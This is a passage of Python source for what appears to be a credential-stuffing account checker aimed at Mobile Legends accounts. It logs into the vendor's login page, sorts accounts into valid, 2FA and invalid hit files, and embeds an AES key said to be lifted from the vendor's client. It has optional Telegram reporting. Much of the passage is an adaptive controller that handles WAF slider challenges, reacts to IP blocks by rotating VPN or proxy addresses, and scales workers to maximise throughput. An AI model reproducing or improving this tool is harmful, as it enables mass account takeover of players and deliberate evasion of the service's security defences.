        from info import get_full_upas_info as _gfui
        get_full_upas_info = _gfui
    except ImportError:
        pass
    try:
        from info import _check_account_ban as _cab
        _check_account_ban = _cab
    except ImportError:
        pass
    INFO_OK = True
except Exception as _e:
    INFO_IMPORT_ERR = f"{type(_e).__name__}: {_e}"

# ── Paths & Globals ──────────────────────────────────────────────────────────
BASE         = os.path.dirname(os.path.abspath(__file__))
PROJECT_ROOT = os.path.abspath(os.path.join(BASE, '..'))
OUTPUT_DIR   = os.path.join(BASE, 'output')
DEVICES_FILE = os.path.join(BASE, 'devices.txt')
os.makedirs(OUTPUT_DIR, exist_ok=True)

LOGIN_PAGE   = 'https://mtacc.mobilelegends.com/v3.0/inapp/login-new'
API_URL      = 'https://mtpassapi.mobilelegends.com/mpass'  # NOTE: not called directly; responses captured via page.on("response")

# Moonton cryptographic key (from module 284 / checker.js)
AES_KEY = b'9eecd7fdd903ad7d009d281a91619639'

# Telegram Config (Optional via ENV)
TG_TOKEN = os.environ.get('TG_TOKEN', '')
TG_CHAT  = os.environ.get('TG_CHAT', '')
TG_ON    = bool(TG_TOKEN and TG_CHAT)

# Defaults
HEADLESS             = True
NUM_CONTEXTS         = 1
TWO_TAB              = False
MAX_WAF_RETRY        = 2   # FIX: 4→2; worst-case 1 new context per account, not 2
ACCOUNTS_PER_SESSION = 150  # FIX: 25→150; reduce full page reload frequency (~17MB/reload)
DEBUG                = False
PROXY_ENABLED        = False
TRACK_BYTES          = os.environ.get('UFAS_TRACK_BYTES', '').strip() == '1'
PROXY_FILE           = ''
PROXY_TEST_TIMEOUT   = 15

# FIX: Cache browser storage state so CDN assets (alicdn, moontontech) are not
# re-downloaded on every new_context. File is automatically removed after > 1 day.
CACHE_STATE_FILE     = os.path.join(BASE, '.browser_vpn_cache_state.json')

# Output files
FILES = {
    'VALID': 'hit_valid.txt',
    'FULL': 'full_info_upas_valid.txt',
    'OTP': 'hit_2fa.txt',
    'INVALID': 'invalid.txt',
    'ERR': 'err.txt'
}

# ── UI & Color Styling (universal terminal compatible) ───────────────────────
_IS_TTY = bool(getattr(sys.stdout, 'isatty', lambda: False)())
_TERM = os.environ.get('TERM', '').lower()
_NO_COLOR = bool(os.environ.get('NO_COLOR')) or _TERM == 'dumb'
_COLOR_OK = (not _NO_COLOR) and (_IS_TTY or bool(os.environ.get('FORCE_COLOR')))
if os.name == 'nt' and _COLOR_OK:
    os.system('')  # Enable VT100 on Windows conhost even without colorama
_TRUECOLOR = _COLOR_OK and (
    os.environ.get('COLORTERM', '').lower() in ('truecolor', '24bit')
    or bool(os.environ.get('WT_SESSION'))
)
_LC_RAW = (os.environ.get('LC_ALL') or os.environ.get('LC_CTYPE') or os.environ.get('LANG') or '').upper()
_LC = _LC_RAW.split('.')[0]
_POSIX_UTF_ENV = (os.name == 'nt') or ('UTF' in _LC_RAW) or (not _LC_RAW and 'utf' in _ORIG_ENC)
_UTF_OK = (
    not bool(os.environ.get('NO_UTF8'))
    and ('--ascii' not in sys.argv)
    and ('utf' in (getattr(sys.stdout, 'encoding', None) or '').lower())
    and _POSIX_UTF_ENV
    and _TERM not in ('linux', 'vt100', 'vt220', 'vt102', 'ansi', 'dumb', '')
    and _LC not in ('C', 'POSIX')
)

CYAN   = (75, 220, 255)
PURPLE = (175, 95, 255)
GREEN  = (80, 235, 155)
GOLD   = (255, 205, 80)
RED    = (255, 85, 105)
WHITE  = (238, 242, 255)
GRAY   = (125, 135, 160)
_ANSI16 = {
    CYAN: '\033[96m', PURPLE: '\033[95m', GREEN: '\033[92m',
    GOLD: '\033[93m', RED: '\033[91m', WHITE: '\033[97m', GRAY: '\033[90m',
}

RESET = '\033[0m' if _COLOR_OK else ''
DIM = '\033[2m' if _COLOR_OK else ''
BD = '\033[1m' if _COLOR_OK else ''
G = '\033[92m' if _COLOR_OK else ''
R = '\033[91m' if _COLOR_OK else ''
Y = '\033[93m' if _COLOR_OK else ''
W = '\033[0m' if _COLOR_OK else ''

def rgb(r, g, b):
    if not _COLOR_OK:
        return ''
    if _TRUECOLOR:
        return f"\033[38;2;{r};{g};{b}m"
    return _ANSI16.get((r, g, b), '')

def c(co): return rgb(*co)

BT, BTR, BBL, BBR, BH, BV, ST, STR, SBL, SBR, BAR_F, BAR_E, S_OK, S_ERR, S_STAR, S_ASK, S_YN = (
    ('╭', '╮', '╰', '╯', '─', '│', '┌', '┐', '└', '┘', '█', '░', '✓', '✗', '★', '◈', '❯')
    if _UTF_OK else
    ('+', '+', '+', '+', '-', '|', '+', '+', '+', '+', '#', '.', '+', 'x', '*', '>', '>')
)

def p_out(t, end="\n"):
    try:
        print(t, end=end, flush=True)
    except Exception:
        print(t.encode("ascii", "ignore").decode(), end=end, flush=True)

def clear_line():
    if _COLOR_OK:
        p_out("\033[2K\r", end="")
    elif _IS_TTY:
        p_out("\r", end="")

def now():
    return datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')

def dbg(msg):
    if DEBUG and not _TUI_ACTIVE:
        clear_line()
        clean = str(msg).strip()
        if len(clean) > 95:
            clean = clean[:92] + '...'
        p_out(f"  {c(GRAY)}[{now()[11:]}]{W} {clean}")
        print_progress()

def shortpath(path_str):
    try:
        r = os.path.relpath(path_str, BASE)
        return path_str if r.startswith("..") else r
    except Exception:
        return str(path_str)

stats = {
    'valid': 0, 'invalid': 0, 'otp': 0, 'error': 0, 'waf': 0,
    'checked': 0, 'total': 0, 'start': 0.0, 'waf_solved': 0, 'waf_blocked': 0,
    'proxy_ctx': 0,
    'rank_mythic': 0, 'rank_legend': 0, 'rank_epic': 0, 'rank_other': 0,
    'peak_skins': 0, 'peak_lvl': 0,
    'proxy_label': 'None', 'workers': 0, 'workers_total': 0, 'status': 'RUNNING', 'exit_reason': '',
    'bytes_used': 0, 'bytes_tx': 0, 'bytes_rx': 0, 'proxy_mode': 'vpn', 'lookup_pending': 0,
}

_TUI_ACTIVE = False
_LAST_RENDER = 0.0
_LIVE_LOGS = deque(maxlen=60)
_TOP_HITS = []
_ANSI_RE = re.compile(r'\033\[[0-9;]*m')

class SmartController:
    """Core stability controller: rolling telemetry, AIMD worker governor, plateau calibration, and VPN/browser orchestration."""
    _LABELS = {
        'waf': ('WAF', 'Aliyun WAF/Slider'),
        'waf_blk': ('405BLK', '405 IP Blocked'),
        'proxy': ('PROXY', 'Proxy Lag/Timeout'),
        'lock': ('LOCK', 'Tab/IPC/Gate Lock'),
        'lookup': ('LOOKUP', 'Info/TG Lookup'),
        'retry': ('RETRY', 'Retry Loop'),
    }

    def __init__(self, window_s: float = 30.0):
        self.window_s = window_s
        self._slot_cond: asyncio.Condition | None = None
        self.reset()

    def _get_slot_cond(self) -> asyncio.Condition:
        if self._slot_cond is None:
            self._slot_cond = asyncio.Condition()
        return self._slot_cond

    def reset(self, now_t: float | None = None):
        t = time.monotonic() if now_t is None else now_t
        self.start_t = t
        self.node_start_t = t
        self.last_check_t = t
        self.last_alert_t = 0.0
        self.pause_until_t = 0.0
        self.drop_since_t = 0.0
        self.last_heal_t = 0.0
        self.last_action_t = 0.0
        self.last_scale_t = t
        self.scale_up_cooldown_t = t + 20.0
        self.min_workers = 1
        self.start_workers = 1
        self.target_workers = 1
        self.max_workers = 1
        self.auto_scale = False
        self.dead_workers: set[int] = set()
        self.last_up_ok_t = 0.0
        self.smart_note = 'INIT'
        self.total_checks = 0
        self.node_checks = 0
        self.node_waf = 0
        self.node_tmo = 0
        self.peak_rate = 0.0
        self.session_peak = 0.0
        self.was_drop = False
        self.samples: deque[float] = deque()
        self.stalls: deque[tuple[float, str, float]] = deque()
        self.latencies: deque[tuple[float, float]] = deque(maxlen=60)
        self.outcomes: deque[tuple[float, str]] = deque(maxlen=40)
        self.node_plateaus: deque[float] = deque(maxlen=3)
        self.totals: dict[str, float] = {k: 0.0 for k in self._LABELS}

    def configure_workers(self, min_w: int, start_w: int, max_w: int, auto_scale: bool, now_t: float | None = None):
        t = time.monotonic() if now_t is None else now_t
        self.min_workers = max(1, int(min_w))
        self.max_workers = max(self.min_workers, int(max_w))
        self.start_workers = max(self.min_workers, min(self.max_workers, int(start_w)))
        self.target_workers = self.start_workers
        self.auto_scale = bool(auto_scale)
        self.last_scale_t = t
        self.scale_up_cooldown_t = t + 20.0
        self.smart_note = f"{self.target_workers}/{self.max_workers}w"

    def live_workers(self) -> int:
        return sum(1 for i in range(self.target_workers) if i not in self.dead_workers)

    def mark_worker_dead(self, wid: int):
        self.dead_workers.add(int(wid))
        # ponytail: if all active workers died while headroom slots wait, promote max_workers so pool never deadlocks
        if self.live_workers() == 0 and self.target_workers < self.max_workers:
            self.target_workers = self.max_workers
        stats['workers'] = self.live_workers()

    async def set_target_workers(self, new_w: int, note: str = '', now_t: float | None = None):
        clamped = max(self.min_workers, min(self.max_workers, int(new_w)))
        old_w = self.target_workers
        t = time.monotonic() if now_t is None else now_t
        if clamped != old_w:
            if clamped < old_w:
                ratio = clamped / max(1, old_w)
                if self.session_peak > 0:
                    self.session_peak *= ratio
                if self.peak_rate > 0:
                    self.peak_rate *= ratio
                self.pause_until_t = max(self.pause_until_t, t + 8.0)
                self.drop_since_t = 0.0
            self.target_workers = clamped
            self.last_scale_t = t
            stats['workers'] = self.live_workers()
        if note:
            self.smart_note = note
        if self._slot_cond is not None:
            async with self._slot_cond:
                self._slot_cond.notify_all()

    async def wait_for_slot(self, wid: int, stop_fn) -> bool:
        while self.target_workers > 0 and wid >= self.target_workers:
            if stop_fn() or len(self.dead_workers) >= self.max_workers:
                return False
            cond = self._get_slot_cond()
            async with cond:
                if wid < self.target_workers:
                    break
                try:
                    await asyncio.wait_for(cond.wait(), timeout=1.5)
                except asyncio.TimeoutError:
                    pass
        return (not stop_fn()) and len(self.dead_workers) < self.max_workers

    def current_node_summary(self, now_t: float | None = None) -> tuple[float, float, float]:
        t = time.monotonic() if now_t is None else now_t
        el = max(1.0, t - self.node_start_t)
        rate = self.node_checks / el
        bad = self.node_waf + self.node_tmo
        waf_ratio = bad / max(1, self.node_checks + bad)
        return rate, waf_ratio, el

    def resume(self, now_t: float | None = None):
        t = time.monotonic() if now_t is None else now_t
        self._prune(t)
        # Calibrate plateau when multiple consecutive nodes stay healthy at a consistent rate
        n_el = t - self.node_start_t
        if n_el >= 18.0 and self.node_checks >= 12 and self.session_peak > 0:
            n_rate, n_waf, _ = self.current_node_summary(t)
            win_tot = sum(d for _, _, d in self.stalls)
            lock_tot = sum(d for _, k, d in self.stalls if k == 'lock')
            lock_pct = (lock_tot / win_tot) if win_tot > 0 else 0.0
            if n_waf < 0.20 and lock_pct < 0.15:
                self.node_plateaus.append(n_rate)
                if len(self.node_plateaus) == 3 and max(self.node_plateaus) < self.session_peak * 0.80:
                    self.session_peak = 0.85 * self.session_peak + 0.15 * max(self.node_plateaus)
                    self.node_plateaus.clear()
        self.node_start_t = t
        self.node_checks = 0
        self.node_waf = 0
        self.node_tmo = 0
        self.last_check_t = t
        self.pause_until_t = t + 10.0
        # ponytail: keep session_peak intact across rotations so repeated bad nodes never blind the detector
        self.peak_rate = 0.0
        self.drop_since_t = 0.0
        self.was_drop = False
        self.samples.clear()
        self.stalls.clear()
        self.outcomes.clear()

    def _prune(self, now_t: float):
        cut = now_t - self.window_s
        while self.samples and self.samples[0] < cut:
            self.samples.popleft()
        while self.stalls and self.stalls[0][0] < cut:
            self.stalls.popleft()
        cut_out = now_t - 45.0
        while self.outcomes and self.outcomes[0][0] < cut_out:
            self.outcomes.popleft()
        while self.latencies and self.latencies[0][0] < cut_out:
            self.latencies.popleft()

    def mark_check(self, now_t: float | None = None):
        t = time.monotonic() if now_t is None else now_t
        self.total_checks += 1
        self.node_checks += 1
        self.last_check_t = t
        self.samples.append(t)
        self._prune(t)
        if len(self.samples) >= 8:
            span = t - self.samples[0]
            if span >= 12.0:
                rate_now = (len(self.samples) - 1) / span
                self.peak_rate = max(self.peak_rate, rate_now)
                if len(self.samples) >= 14 and span >= 18.0:
                    self.session_peak = max(self.session_peak, rate_now)

    def on_outcome(self, kind: str, resp_dt: float = 0.0, now_t: float | None = None):
        t = time.monotonic() if now_t is None else now_t
        self.outcomes.append((t, kind))
        if resp_dt > 0.0 and kind == 'OK':
            self.latencies.append((t, resp_dt))
        if kind in ('WAF', 'WAF_BLK'):
            self.node_waf += 1
        elif kind == 'TMO':
            self.node_tmo += 1
        self._prune(t)

    def adaptive_wait_s(self, req_dispatched: bool) -> float:
        if not req_dispatched:
            return 5.0
        if len(self.latencies) < 5:
            return 10.5
        vals = sorted(d for _, d in self.latencies)
        p95 = vals[min(len(vals) - 1, int(len(vals) * 0.95))]
        return max(7.0, min(14.0, p95 * 2.5))

    def record_stall(self, kind: str, dur_s: float, now_t: float | None = None):
        if dur_s < 0.25 or kind not in self.totals:
            return
        t = time.monotonic() if now_t is None else now_t
        self.stalls.append((t, kind, dur_s))
        self.totals[kind] += dur_s
        self._prune(t)

    def _dominant(self, by_kind: dict[str, float]) -> tuple[str, str, int]:
        tot = sum(by_kind.values())
        if tot < 1.5:
            return 'SLOW', 'Low Throughput', 0
        k, v = max(by_kind.items(), key=lambda kv: kv[1])
        tag, desc = self._LABELS.get(k, ('SLOW', 'Low Throughput'))
        return tag, desc, int(v * 100 / tot)

    def evaluate(self, now_t: float | None = None) -> tuple[bool, str, str, int, float, float]:
        t = time.monotonic() if now_t is None else now_t
        self._prune(t)
        elapsed = max(t - self.start_t, 0.0)
        idle_s = max(t - self.last_check_t, 0.0)
        # Wider window on 1-2 workers avoids 1-check discrete jitter false-drops while keeping >=3w fast.
        win_s = 24.0 if self.target_workers <= 2 else 12.0
        recent_span = min(win_s, max(elapsed, 1.0))
        recent_cut = t - win_s
        recent_cnt = sum(1 for ts in self.samples if ts >= recent_cut)
        cur_rate = 0.0 if idle_s >= 15.0 else (recent_cnt / max(recent_span, 10.0))
        target_peak = max(self.peak_rate, self.session_peak * 0.85)
        warmed = self.total_checks >= 6 and elapsed >= 12.0 and target_peak > 0 and t >= self.pause_until_t
        is_drop = warmed and (cur_rate < target_peak * 0.58 or (idle_s >= 10.0 and stats.get('workers', 0) > 0))
        if is_drop:
            if self.drop_since_t == 0.0:
                self.drop_since_t = t
        elif warmed and target_peak > 0 and cur_rate >= target_peak * 0.70:
            self.drop_since_t = 0.0
        win_totals = {}
        for _, k, d in self.stalls:
            win_totals[k] = win_totals.get(k, 0.0) + d
        tag, desc, pct = self._dominant(win_totals)
        return is_drop, tag, desc, pct, cur_rate, target_peak

    def _window_ratios(self, now_t: float) -> tuple[int, float, float, float]:
        self._prune(now_t)
        n = len(self.outcomes)
        if n == 0:
            return 0, 0.0, 0.0, 0.0
        waf_r = sum(1 for _, k in self.outcomes if k == 'WAF') / n
        tmo_r = sum(1 for _, k in self.outcomes if k in ('TMO', 'NET')) / n
        win_tot = sum(d for _, _, d in self.stalls)
        lock_r = (sum(d for _, k, d in self.stalls if k == 'lock') / win_tot) if win_tot > 1.5 else 0.0
        return n, waf_r, tmo_r, lock_r

    def should_auto_heal(self, now_t: float | None = None, min_drop_s: float = 10.0, cooldown_s: float = 28.0) -> tuple[bool, str, float, float]:
        t = time.monotonic() if now_t is None else now_t
        is_drop, tag, _, _, cur_r, peak_r = self.evaluate(t)
        if not is_drop or peak_r < 0.6:
            return False, tag, cur_r, peak_r
        if t < (self.pause_until_t + 8.0) or (t - self.last_heal_t) < cooldown_s:
            return False, tag, cur_r, peak_r
        if self.drop_since_t <= 0.0 or (t - self.drop_since_t) < min_drop_s:
            return False, tag, cur_r, peak_r
        return True, tag, cur_r, peak_r

    def decide_action(self, avail_mb: float, can_rotate_vpn: bool, ctx_age: int,
                      is_recycling: bool, now_t: float | None = None,
                      ram_floor_mb: float = 360.0, ctx_age_limit: int = 0) -> tuple[str, dict]:
        """Single centralized decision per tick: RECYCLE_BROWSER / ROTATE_VPN / SCALE_UP / NONE."""
        t = time.monotonic() if now_t is None else now_t
        is_drop, tag, _, _, cur_r, peak_r = self.evaluate(t)
        n_out, waf_r, tmo_r, lock_r = self._window_ratios(t)

        # Global cooldown between heavy actions
        if (t - self.last_action_t) < 6.0:
            return 'NONE', {}

        _age_thr = int(ctx_age_limit) if ctx_age_limit > 0 else max(900, self.target_workers * 75)
        if not is_recycling and (
            (tag == 'LOCK' and is_drop and lock_r >= 0.55 and (peak_r >= 0.45 or lock_r >= 0.65) and (t - self.last_heal_t) >= 25.0)
            or (avail_mb > 0 and avail_mb < ram_floor_mb and (t - self.last_heal_t) >= 45.0)
            or (ctx_age >= _age_thr and (t - self.last_heal_t) >= 45.0)
        ):
            if (t - self.pause_until_t) >= 8.0:
                self.scale_up_cooldown_t = max(self.scale_up_cooldown_t, t + 25.0)
                why_rec = f"RAM {int(avail_mb)}MB" if (avail_mb > 0 and avail_mb < ram_floor_mb) else (tag if is_drop else 'ctx_age')
                return 'RECYCLE_BROWSER', {'cur_r': cur_r, 'peak_r': peak_r, 'reason': why_rec}

        # Severe VPN/Proxy WAF degradation after enough samples -> rotate IP
        if can_rotate_vpn and cur_r < 0.30 and (t - self.pause_until_t) >= 22.0 and (self.last_heal_t <= 0.0 or (t - self.last_heal_t) >= 75.0):
            bad_stat = (n_out >= 16 and (waf_r + tmo_r) >= 0.70)
            heal_drop, _, _, _ = self.should_auto_heal(t)
            if bad_stat or (heal_drop and tag != 'LOCK' and not (tag == 'WAF' and (waf_r + tmo_r) < 0.40)):
                why = f"WAF/TMO {int((waf_r+tmo_r)*100)}%" if bad_stat else f"{cur_r:.2f}/{peak_r:.2f}/s ({tag})"
                return 'ROTATE_VPN', {'tag': tag, 'cur_r': cur_r, 'peak_r': peak_r, 'reason': why}

        # AIMD step-down only above initial start_w when post-scale contention/WAF/RAM pressure appears.
        if (
            self.auto_scale
            and self.target_workers > max(self.min_workers, self.start_workers)
            and (t - self.last_scale_t) >= 15.0
            and t >= self.pause_until_t
            and (
                (n_out >= 8 and (waf_r >= 0.25 or tmo_r >= 0.20))
                or (is_drop and lock_r >= 0.40)
                or (avail_mb > 0 and avail_mb < ram_floor_mb + 120.0)
            )
        ):
            self.scale_up_cooldown_t = max(self.scale_up_cooldown_t, t + 60.0)
            why_dn = f"RAM {int(avail_mb)}MB" if (avail_mb > 0 and avail_mb < ram_floor_mb + 120.0) else (f"WAF {int(waf_r*100)}%" if waf_r >= 0.25 else tag)
            return 'SCALE_DOWN', {'new_w': self.target_workers - 1, 'cur_r': cur_r, 'reason': why_dn}

        # Healthy state & still below max_workers -> try gradual +1 scale up
        if (
            self.auto_scale
            and self.target_workers < self.max_workers
            and not is_drop
            and self.total_checks >= 6
            and t >= (self.pause_until_t + 6.0)
            and t >= self.scale_up_cooldown_t
            and (t - self.last_scale_t) >= 12.0
            and waf_r < 0.12 and tmo_r < 0.08 and lock_r < 0.12
            and (avail_mb <= 0 or avail_mb >= ram_floor_mb + 290.0)
        ):
            self.last_up_ok_t = t
            return 'SCALE_UP', {'new_w': self.target_workers + 1, 'cur_r': cur_r}

        up_mark = '+' if (self.last_up_ok_t > 0 and (t - self.last_up_ok_t) < 15.0) else ''
        self.smart_note = f"{self.live_workers()}/{self.max_workers}w{up_mark} {cur_r:.1f}/s"
        return 'NONE', {}

    def maybe_alert(self, now_t: float | None = None) -> str | None:
        t = time.monotonic() if now_t is None else now_t
        is_drop, tag, desc, pct, cur_r, peak_r = self.evaluate(t)
        if is_drop:
            drop_pct = max(0, min(99, int((1.0 - cur_r / max(peak_r, 0.01)) * 100)))
            n_out, waf_r, tmo_r, lock_r = self._window_ratios(t)
            idle_s = max(t - self.last_check_t, 0.0)
            # Suppress routine 1-check variance alerts while sliders and requests are healthy.
            if tag in ('WAF', 'SLOW') and drop_pct < 65 and idle_s < 12.0 and n_out >= 6 and waf_r < 0.15 and tmo_r < 0.15 and lock_r < 0.25:
                return None
            if not self.was_drop or (t - self.last_alert_t) >= 25.0:
                self.was_drop = True
                self.last_alert_t = t
                why = f"{desc} {pct}%" if pct else desc
                msg = f"DROP -{drop_pct}% ({cur_r:.2f} vs {peak_r:.2f}/s) -> {why}"
                _LIVE_LOGS.append(f" {c(GOLD)}!{W}  {c(GOLD)}{msg[:54]}{W}")
                return msg
        elif self.was_drop and peak_r > 0 and cur_r >= peak_r * 0.72:
            self.was_drop = False
        return None

    def summary(self) -> str:
        tot = sum(self.totals.values())
        if tot < 3.0:
            return ""
        parts = [f"{self._LABELS[k][0]} {int(v * 100 / tot)}%" for k, v in sorted(self.totals.items(), key=lambda kv: -kv[1]) if v >= 1.0][:2]
        return " | ".join(parts)

_SpeedDetector = SmartController
_PERF = SmartController()

def _fmt_bytes(b: int) -> str:
    if b < 1024: return f"{b} B"
    if b < 1048576: return f"{b/1024:.1f} KB"
    if b < 1073741824: return f"{b/1048576:.2f} MB"
    return f"{b/1073741824:.2f} GB"

def _char_w(ch: str) -> int:
    if unicodedata.combining(ch):
        return 0
    return 2 if unicodedata.east_asian_width(ch) in ('W', 'F') else 1

def _vis_len(s: str) -> int:
    return sum(_char_w(ch) for ch in _ANSI_RE.sub('', s))

def _clip_ansi(s: str, w: int) -> str:
    if w <= 0 or _vis_len(s) <= w:
        return s if w > 0 else ''
    out, cur, i, has_ansi = [], 0, 0, False
    while i < len(s):
        m = _ANSI_RE.match(s, i)
        if m:
            out.append(m.group(0))
            has_ansi = True
            i = m.end()
            continue
        cw = _char_w(s[i])
        if cur + cw > w:
            break
        out.append(s[i])
        cur += cw
        i += 1
    if has_ansi and W:
        out.append(W)
    return ''.join(out)

def _pad(s: str, w: int) -> str:
    clipped = _clip_ansi(s, w)
    return clipped + (' ' * max(0, w - _vis_len(clipped)))

def _box_line(inner: str, w: int = 68, bc: tuple = RED) -> str:
    return f"{c(bc)}{BV}{W} {_pad(inner, max(1, w - 4))} {c(bc)}{BV}{W}"

def _print_box(title: str, lines: list[str], bc: tuple = CYAN, indent: str = "  ") -> None:
    cols = shutil.get_terminal_size((80, 24)).columns
    w = max(42, min(68, cols - len(indent) - 1))
    inner_w = w - 2
    if title:
        t_vis = f" {title} "
        tl = _vis_len(t_vis)
        left_d = max(1, (inner_w - tl) // 2) if tl < inner_w - 2 else 1
        right_d = max(1, inner_w - tl - left_d)
        top = f"{indent}{c(bc)}{BT}{BH * left_d}{W}{t_vis}{c(bc)}{BH * right_d}{BTR}{W}"
    else:
        top = f"{indent}{c(bc)}{BT}{BH * inner_w}{BTR}{W}"
    p_out("")
    p_out(top)
    for ln in lines:
        p_out(f"{indent}{_box_line(ln, w, bc)}")
    p_out(f"{indent}{c(bc)}{BBL}{BH * inner_w}{BBR}{W}")
    p_out("")

def render_dashboard(force: bool = False):
    global _LAST_RENDER
    if not _TUI_ACTIVE:
        return
    now_t = time.time()
    if not force and (now_t - _LAST_RENDER) < 0.2:
        return
    _LAST_RENDER = now_t

    term_cols, term_rows = shutil.get_terminal_size((80, 24))
    W_OUT = max(40, min(92, term_cols - 1))
    W_IN = W_OUT - 4
    BC = GRAY  # sleek slate/gray border matching HESU layout
    D_DIA, D_DOT, D_TRI, D_CDIA, D_SQ = ('◆', '●', '▸', '◇', '▬') if _UTF_OK else ('*', '*', '>', 'o', '=')

    el = int(max(now_t - stats['start'], 0))
    el_str = f"{el // 3600}:{(el % 3600) // 60:02d}:{el % 60:02d}"
    el_short = f"{el // 3600}h {el % 3600 // 60:02d}m" if el >= 3600 else f"{el // 60}m {el % 60:02d}s"
    ck, tot = stats['checked'], stats['total']
    rate = ck / max(now_t - stats['start'], 0.001)
    cpm = int(rate * 60)
    pct = (ck / tot * 100) if tot else 0.0
    rem = max(0, tot - ck)
    if rate > 0.05 and rem > 0:
        eta_s = int(rem / rate)
        eta_str = f"{eta_s // 3600}h {eta_s % 3600 // 60:02d}m" if eta_s >= 3600 else f"{eta_s // 60}m {eta_s % 60:02d}s"
    elif rem == 0 and tot > 0:
        eta_str = "0m 00s"
    else:
        eta_str = "--"

    st = stats['status']
    if st == 'RUNNING':
        _PERF.maybe_alert()
    is_drop, drop_tag, _, _, _, _ = _PERF.evaluate()
    uptime_str = f"{el // 3600:02d}:{(el % 3600) // 60:02d}:{el % 60:02d}"
    if st == 'WAF_WAIT':
        st_txt = f"{c(RED)}{D_DOT} WAF WAIT{W}"
    elif st == 'REFRESH':
        st_txt = f"{c(CYAN)}{D_DOT} REFRESH 1K{W}"
    elif st == 'DONE':
        st_txt = f"{c(GREEN)}{D_DOT} FINISHED{W}"
    elif is_drop:
        st_txt = f"{c(GOLD)}{D_DOT} DROP:{drop_tag}{W}"
    elif _PERF.smart_note and _PERF.smart_note != 'INIT':
        st_txt = f"{c(GREEN)}{D_DOT} {_PERF.smart_note[:16]}{W}"
    else:
        st_txt = f"{c(GREEN)}{D_DOT} ACTIVE{W}"

    w_live, w_tot = stats['workers'], stats.get('workers_total', stats['workers'])
    _tabs_show = max(1, _ACTIVE_TABS if _ACTIVE_TABS > 1 else (2 if TWO_TAB else 1))
    streams = w_live * _tabs_show
    q_str = _fmt_bytes(stats['bytes_used'])
    bw_kbps = stats['bytes_used'] / max(now_t - stats['start'], 1.0) / 1024.0
    bw_txt = f"{c(GOLD)}{q_str}{W} {c(GRAY)}({bw_kbps:.1f} KB/s){W}"
    mode_tag = f"{_tabs_show}-Tab {'Proxy' if PROXY_ENABLED else 'VPN'}"

    out_lines = [f"{c(BC)}{BT}{BH * (W_OUT - 2)}{BTR}{W}"]

    # Header bar: ◆ Seeker v1 - @lil_voda     ● ACTIVE   01:00:00
    hdr_r = f"{st_txt}   {c(GRAY)}{uptime_str}{W}" if W_IN >= 48 else st_txt
    hdr_l = _pad(
        f"{c(WHITE)}{D_DIA} {BD}Seeker v1{W} {c(GRAY)}-{W} {c(CYAN)}{stats.get('engine_label', '@lil_voda')}{W}",
        max(1, W_IN - _vis_len(hdr_r)),
    )
    out_lines.append(_box_line(f"{hdr_l}{hdr_r}", W_OUT, BC))

    # Top 5-column KPI strip on spacious terminals (matching HESU header cards)
    v_rate_ck = (stats['valid'] / ck * 100) if ck else 0.0
    o_rate_ck = (stats['otp'] / ck * 100) if ck else 0.0
    if W_OUT >= 74 and term_rows >= 29:
        kw = W_IN - 2
        col_w = (kw - 4) // 5
        rem_pad = kw - (col_w * 5 + 4)
        sep = f"{c(GRAY)}{BV}{W}"
        def _kpi_row(vals):
            cells = []
            for idx, (val, col) in enumerate(vals):
                cw = col_w + (rem_pad if idx == 4 else 0)
                val = _clip_ansi(val, cw)
                vis = _vis_len(val)
                lp = max(0, (cw - vis) // 2)
                cells.append(f"{c(col)}{' ' * lp}{val}{' ' * max(0, cw - vis - lp)}{W}")
            return _box_line(f"{c(GRAY)}{BV}{W}{sep.join(cells)}{c(GRAY)}{BV}{W}", W_OUT, BC)

        out_lines.append(_box_line(f"{c(GRAY)}{ST}{BH * kw}{STR}{W}", W_OUT, BC))
        out_lines.append(_kpi_row([
            (f"{BD}{ck:,}", WHITE),
            (f"{BD}{stats['valid']:,}", GREEN),
            (f"{BD}{stats['otp']:,}", GOLD),
            (f"{BD}{rate:.1f}/s", WHITE),
            (f"{BD}{w_live}/{w_tot}", WHITE),
        ]))
        out_lines.append(_kpi_row([
            ("PROCESSED", GRAY), ("VALID", GRAY), ("2FA / OTP", GRAY), ("RATE", GRAY), ("WORKERS", GRAY),
        ]))
        out_lines.append(_kpi_row([
            (f"of {tot:,}", GRAY),
            (f"{v_rate_ck:.1f}%", GOLD),
            (f"{o_rate_ck:.1f}% of chk", GRAY),
            (f"ETA {eta_str}", CYAN),
            (mode_tag, GRAY),
        ]))
        out_lines.append(_box_line(f"{c(GRAY)}{SBL}{BH * kw}{SBR}{W}", W_OUT, BC))

    # Full-width Progress bar line: PROGRESS 72.1% ████████░░░░░ 768/1,065 ETA 1m 57s
    p_right = f" {c(WHITE)}{ck:,}/{tot:,}{W}" + (f"  {c(GRAY)}ETA{W} {c(CYAN)}{eta_str}{W}" if W_OUT >= 62 else "")
    p_left = f"{c(GRAY)}PROGRESS{W} {c(WHITE)}{BD}{pct:5.1f}%{W} " if W_OUT >= 52 else f"{c(GOLD)}{pct:5.1f}%{W} "
    bar_w = max(6, W_IN - _vis_len(p_left) - _vis_len(p_right))
    filled = int(pct / 100 * bar_w)
    pbar = f"{c(GREEN)}{BAR_F * filled}{c(GRAY)}{BAR_E * (bar_w - filled)}{W}"
    out_lines.append(_box_line(f"{p_left}{pbar}{p_right}", W_OUT, BC))

    # 2-Column Body when W_OUT >= 68 and term_rows >= 20
    if W_OUT >= 68 and term_rows >= 20:
        LW = max(32, min(42, (W_IN - 3) // 2))
        RW = W_IN - LW - 3
        sep_col = f" {c(GRAY)}{BV}{W} "

        def _row2(l_txt: str, r_txt: str):
            out_lines.append(_box_line(f"{_pad(l_txt, LW)}{sep_col}{_pad(r_txt, RW)}", W_OUT, BC))

        def _div2():
            out_lines.append(_box_line(f"{c(GRAY)}{BH * LW} {BV} {BH * RW}{W}", W_OUT, BC))

        _div2()
        _row2(f"{c(GRAY)}{BV}{W} {c(WHITE)}{BD}ACCOUNT RESULTS{W}", f"{c(GRAY)}{BV}{W} {c(WHITE)}{BD}SYSTEM{W}")
        i_pct = (stats['invalid'] / ck * 100) if ck else 0.0
        e_pct = (stats['error'] / ck * 100) if ck else 0.0
        px_short = stats['proxy_label'][:max(8, RW - 14)]

        top_pairs = [
            (f" {c(GREEN)}{D_TRI} Valid{W}",     f"{c(GREEN)}{stats['valid']:>5,}{W}  {c(GRAY)}({v_rate_ck:4.1f}%){W}",
             f" {c(CYAN)}{D_CDIA} Workers{W}",  f"{c(CYAN)}{w_live}/{w_tot}{W} {c(GRAY)}({streams} st){W}"),
            (f" {c(RED)}{D_TRI} Invalid{W}",     f"{c(RED)}{stats['invalid']:>5,}{W}  {c(GRAY)}({i_pct:4.1f}%){W}",
